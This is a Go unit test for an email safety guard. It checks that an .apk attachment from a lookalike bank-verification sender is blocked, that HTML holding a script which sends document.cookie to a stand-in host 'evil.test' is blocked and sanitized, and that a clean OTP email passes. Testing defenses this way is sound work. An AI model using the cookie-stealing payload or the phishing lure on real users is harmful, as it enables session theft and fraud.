package guard

import (
	"strings"
	"testing"
)

func TestHardSafetyFloorBlocksMalwareScriptsAndPhishingUnconditionally(t *testing.T) {
	// 1. Executable .apk attachment is ALWAYS blocked even if engine claimed "pass" in monitor_only
	reqAPK := EvaluateRequest{
		From:        "Support <alert@bca-verifikasi.xyz>",
		To:          []string{"user@acme.co.id"},
		Subject:     "Verifikasi Perubahan Tarif",
		Text:        "Install lampiran apk",
		Attachments: []AttachmentMeta{{Filename: "resi_paket.apk", ContentType: "application/vnd.android.package-archive"}},
	}
	merged := EnforceSafetyFloor(reqAPK, GuardVerdict{Verdict: "pass", EffectiveMode: "monitor_only", Grade: "A", DeliverabilityScore: 95})
	if merged.Verdict != "block" || !merged.MalwareDetected || !IsHardFloorBlock(merged) {
		t.Fatalf("expected unbypassable hard-floor block on .apk, got %+v", merged)
	}

	// 2. Active <script> / onerror XSS HTML payload blocked + sanitized cleanly
	reqXSS := EvaluateRequest{
		From:    "sender@example.com",
		To:      []string{"user@acme.co.id"},
		Subject: "Invoice",
		HTML:    `<p>Hi</p><script>fetch("https://evil.test?c="+document.cookie)</script><img src=x onerror="alert(1)">`,
	}
	xssVerdict, triggered := EvaluateHardSafetyFloor(reqXSS)
	if !triggered || xssVerdict.Verdict != "block" {
		t.Fatalf("expected active script HTML to trigger hard safety floor, got %+v", xssVerdict)
	}
	sanitized := SanitizeDangerousHTML(reqXSS.HTML)
	if strings.Contains(strings.ToLower(sanitized), "<script") || strings.Contains(strings.ToLower(sanitized), "onerror=") {
		t.Fatalf("expected dangerous HTML neutralized, got %q", sanitized)
	}

	// 3. Clean transactional OTP passes safety floor untouched
	reqClean := EvaluateRequest{
		From:    "Acme Security <no-reply@acme.co.id>",
		To:      []string{"budi@gmail.com"},
		Subject: "Your verification code is 492810",
		Text:    "Your code is 492810. Valid for 5 minutes.",
		HTML:    "<p>Your code is <strong>492810</strong>.</p>",
	}
	if _, bad := EvaluateHardSafetyFloor(reqClean); bad {
		t.Fatalf("expected clean OTP not to trigger hard safety floor")
	}
}
